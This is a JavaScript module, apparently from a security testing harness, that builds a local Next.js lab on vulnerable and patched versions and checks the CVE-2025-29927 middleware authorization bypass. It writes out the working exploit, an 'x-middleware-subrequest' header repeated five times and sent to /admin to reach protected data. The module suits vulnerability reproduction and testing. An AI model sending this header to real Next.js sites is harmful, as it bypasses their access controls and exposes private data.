// Reference lab on the REAL package: Next.js (pages router) with authorization in middleware.
// middleware.js refuses /admin/* without an admin session cookie. Vulnerable: next 15.2.2,
// which skips middleware when the request carries x-middleware-subrequest naming the
// middleware up to the recursion limit ("middleware:middleware:middleware:middleware:middleware"
// for a root middleware.js on 13.2+) (GHSA-f82v-jwr5-mffw, CVE-2025-29927). Patched: 15.2.3.
// Each version is built once (next build, telemetry off) into a cache folder and served with
// next start on 127.0.0.1.
import { spawn, spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:net';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { client } from './_kit.mjs';

export const meta = { playbook: 'framework-internal-middleware-bypass' };
const here = dirname(fileURLToPath(import.meta.url));

const FILES = {
  'package.json': '{ "name": "ridge-console", "private": true }',
  'middleware.js': `import { NextResponse } from 'next/server';
export function middleware(req) {
  if (req.cookies.get('session')?.value !== 'admin-session') {
    return NextResponse.json({ error: 'admin login required' }, { status: 401 });
  }
  return NextResponse.next();
}
export const config = { matcher: ['/admin/:path*'] };
`,
  'pages/index.js': `export default function Home() {
  return <main><h1>Ridge</h1><p>Status: all systems normal.</p><a href="/admin">Admin console</a></main>;
}
`,
  'pages/admin/index.js': `export async function getServerSideProps() {
  return { props: { keys: [{ name: 'billing-export', secret: 'NEXT-ADMIN-MARKER-9b04' }] } };
}
export default function Admin({ keys }) {
  return <main><h1>Admin console</h1><ul>{keys.map((k) => <li key={k.name}>{k.name}: {k.secret}</li>)}</ul></main>;
}
`,
};

const env = { ...process.env, NEXT_TELEMETRY_DISABLED: '1', NODE_ENV: 'production' };

function buildDir(version) {
  const hash = createHash('sha256').update(version).update(JSON.stringify(FILES)).digest('hex').slice(0, 12);
  const dir = join(tmpdir(), 'loid-reference-labs', `next-${version}-${hash}`);
  if (existsSync(join(dir, '.next', 'BUILD_ID'))) return dir;
  rmSync(dir, { recursive: true, force: true });
  for (const [name, body] of Object.entries(FILES)) {
    mkdirSync(dirname(join(dir, name)), { recursive: true });
    writeFileSync(join(dir, name), body);
  }
  mkdirSync(join(dir, 'node_modules'));
  symlinkSync(realpathSync(join(here, 'node_modules', `next-${version}`)), join(dir, 'node_modules', 'next'));
  for (const p of ['react', 'react-dom']) symlinkSync(realpathSync(join(here, 'node_modules', p)), join(dir, 'node_modules', p));
  const b = spawnSync(process.execPath, [join(dir, 'node_modules', 'next', 'dist', 'bin', 'next'), 'build'], { cwd: dir, env, encoding: 'utf8' });
  if (b.status !== 0) throw new Error(`next ${version} build failed: ${(b.stderr || b.stdout).slice(-400)}`);
  return dir;
}

const freePort = () =>
  new Promise((resolve) => {
    const s = createServer().listen(0, '127.0.0.1', () => {
      const { port } = s.address();
      s.close(() => resolve(port));
    });
  });

export async function start({ patched }) {
  const version = patched ? '15.2.3' : '15.2.2';
  const dir = buildDir(version);
  const port = await freePort();
  const proc = spawn(process.execPath, [join(dir, 'node_modules', 'next', 'dist', 'bin', 'next'), 'start', '-p', String(port), '-H', '127.0.0.1'], { cwd: dir, env, stdio: 'ignore' });
  const url = `http://127.0.0.1:${port}`;
  for (let i = 0; ; i++) {
    try {
      await fetch(`${url}/`);
      break;
    } catch {
      if (i > 120) throw new Error(`next ${version} did not start`);
      await new Promise((r) => setTimeout(r, 250));
    }
  }
  return {
    url,
    close: () =>
      new Promise((resolve) => {
        proc.once('exit', resolve);
        proc.kill();
      }),
  };
}

export async function verify(base) {
  const http = client(base);
  const home = await http('GET', '/');
  const nf = await http('GET', '/no-such-route-404');
  const ctl = await http('GET', '/admin');
  const ghost = await http('GET', '/admin/no-such-page'); // middleware ran before routing: 401, not 404
  const oldForm = await http('GET', '/admin', { headers: { 'x-middleware-subrequest': 'middleware' } });
  const hit = await http('GET', '/admin', { headers: { 'x-middleware-subrequest': 'middleware:middleware:middleware:middleware:middleware' } });
  return {
    control: home.text.includes('/_next/static/') && nf.status === 404 && ctl.status === 401 && ghost.status === 401,
    controlEvidence: `home has /_next/static/ ${home.text.includes('/_next/static/')}, unknown route ${nf.status}, /admin ${ctl.status}, unknown /admin page ${ghost.status}, single "middleware" form ${oldForm.status}`,
    ok: hit.status === 200 && hit.text.includes('NEXT-ADMIN-MARKER'),
    evidence: `x-middleware-subrequest: middleware×5 → /admin ${hit.status}`,
    steps: ['framework-and-gate', 'map-protected-routes', 'internal-variants', 'verify'],
  };
}
